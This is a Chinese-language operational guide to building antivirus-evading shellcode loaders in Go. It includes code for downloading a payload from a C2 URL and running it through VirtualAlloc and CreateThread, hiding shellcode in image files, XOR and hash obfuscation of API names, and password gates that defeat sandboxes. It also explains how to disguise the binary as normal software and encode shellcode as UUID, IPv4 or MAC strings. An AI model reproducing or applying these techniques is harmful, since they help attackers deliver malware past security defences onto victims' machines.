# 加载器进阶技巧（分离加载 / 字符串变形 / 模拟正常程序 / 参数口令）

> 来源：《4.杀软查杀方式和shellcode处理》《谁说go过不了360》《木马免杀四步》整理。

## 1. 分离加载（对抗云沙箱）

把 shellcode 从 exe 里拆出去，exe 运行时再拿：

| 方式 | 做法 | 备注 |
|---|---|---|
| 本地文件 | exe 读当前目录 `payload.bin` / `config.ini` | 需同目录放文件 |
| 图片尾 | 把 shellcode 追加到 `tom.png` 末尾，读时 `f.seek(offset)` 读后半段 | 伪装成图片；记录起始 offset |
| HTTP 下载 | `http.Get("http://x/payload.bin")` → `io.ReadAll` | 沙箱断网/无此 URL 时拿不到 → 不执行；需可控 C2 |

**原理**：云沙箱里只有 exe、没有 shellcode 文件/下载不到 → 无法触发行为 → 判白。
**代价**：依赖外部文件/网络，实战稳定性略降。

Go 关键代码（HTTP 分离）：

```go
resp, err := http.Get(url)
if err != nil { os.Exit(0) }
sc, _ := io.ReadAll(resp.Body)
// → 再走 VirtualAlloc → RtlMoveMemory → CreateThread
```

## 2. 字符串/API 变形

### 2.1 延迟加载 NewLazyDLL（不要 MustLoadDLL）

```go
kernel32 := syscall.NewLazyDLL("kernel32.dll")   // 运行时才加载
VirtualAlloc := kernel32.NewProc("VirtualAlloc")
```

> `MustLoadDLL("ntdll.dll")` 已被主流杀软标记 → 必须规避。

### 2.2 字符串 XOR（build.py 已内置）

DLL 名/API 名先异或，运行时 `fn_xor(dllBytes, key)` 还原：

```go
d1 := []byte{...} // xor("kernel32.dll", k)
lib, _ := syscall.LoadLibrary(fn_xor(d1, k))
pVA, _ := syscall.GetProcAddress(lib, fn_xor(d3, k3))
```

### 2.3 API Hash（更强，可选）

遍历导出表算 hash 找函数，二进制里不出现函数名：

```go
func getHashFromString(s string) uint32 { // 该算法见《木马免杀四步》
    var h uint32 = 0x35
    for i := 0; i < len(s); i++ {
        h += (h*0xab10f29e + uint32(s[i])) & 0xffffff
    }
    return h
}
```

配合 `GetModuleHandleA` + 遍历 `IMAGE_EXPORT_DIRECTORY`。

### 2.4 用 `golang.org/x/sys/windows` 替代 `syscall`

两套包都能调 Windows API；换包能改变编译特征。也可以交替使用。

## 3. 模拟正常程序（对抗启发式 QVM / 行为）

- 用 **GUI 子系统**（`-H windowsgui` / `/SUBSYSTEM:WINDOWS`）而不是 Console 项目；
- 添加**图标 / 版本信息 / 产品名**（Resource Hacker 偷正常 exe 的资源）；
- 体积别太极端：加上无意义代码、随机变量、垃圾运算（build.py 已内置 junk code）；
- 加少量友好行为（例如打开一个正常窗口/读个配置）让行为图谱像正常软件；
- **不要**在代码/字符串里出现 `shellcode`/`msf`/`cobaltstrike` 等关键词。

## 4. 强参数启动（口令门）

```go
if len(os.Args) < 2 || os.Args[1] != "dabaige" { os.Exit(0) }
```

- 参数错/无参 → 直接退出，沙箱"无参运行"看不到任何行为；
- 参数应选不常见口令（不要 `password`/`123456`）；
- 若杀软对命令行参数拉黑（如 mimikatz 的 `sekurlsa::`）：先用 **donut** 把目标 exe+参数转成 shellcode 再走加载器。

## 5. 加密数据的外置编码

| 编码 | 运行时还原 API | 说明 |
|---|---|---|
| Base64 | 自写 base64 解码 | 简单，但长度膨胀 |
| UUID 字符串 | `rpcrt4.dll!UuidFromStringA` | 每个 UUID 16 字节原码 |
| MAC 字符串 | `ntdll.dll!RtlEthernetStringToAddressA` | 每 6 字节一组 |
| IPv4 字符串 | `ntdll.dll!RtlIpv4StringToAddressA` | 每 4 字节一组 |
| 资源节 `#pragma data_seg` | 直接读段 | 把 shellcode 放 .rsrc 等资源段 |

> UUID/IPv4/MAC 的编码文件在 `K:\学习资料`（shellcode_2_uuid.py 等）有出处，可参考原理自写 Go 解码。

## 6. 内存分配替代（别只 VirtualAlloc）

| 分配函数 | 说明 |
|---|---|
| `VirtualAlloc` | 最常见的 RWX 分配（被重点监控） |
| `HeapCreate` + `HeapAlloc`（`RtlCreateHeap`） | 堆上分配可执行内存（`0x00040000` = HEAP_CREATE_ENABLE_EXECUTE） |
| `GlobalAlloc` | 全局内存块 |
| `LocalReAlloc` | 重分配 |
| `CoTaskMemAlloc` | COM 内存 |
| `VirtualProtect` / 改 data 段为 RWE | 把已有数据段改成可执行，少用 VirtualAlloc |

## 7. 执行后行为

- 执行完可 `VirtualFree` 释放页面（减少痕迹）；
- 线程执行后 `WaitForSingleObject(h, INFINITE)` 保持进程存活，别让沙箱瞬退；
- 卸载 DLL（`FreeLibrary`）可选。

## 8. 排障顺序（不上线/秒退）

1. 先看是不是**没加密/明文特征** → 上 SGN / 多字节 XOR；
2. 导入表/字符串是否还有明文 API → 用 `String` / `pestudio` 扫；
3. 是不是**沙箱/虚拟机** → 按 `anti-sandbox.md` 加检测；
4. 是否**强参数/联网**条件没满足（无参/断网）；
5. 用 `dumpbin /imports` / `pestudio` 看可疑点；VT 看报毒家族（HEUR/QVM/Generic 哪个）。

## 9. 变更记录

- 2026-12-21 v2：新增本文件（分离加载 / API Hash / 强参数 / 外置编码 / 内存分配替代）。
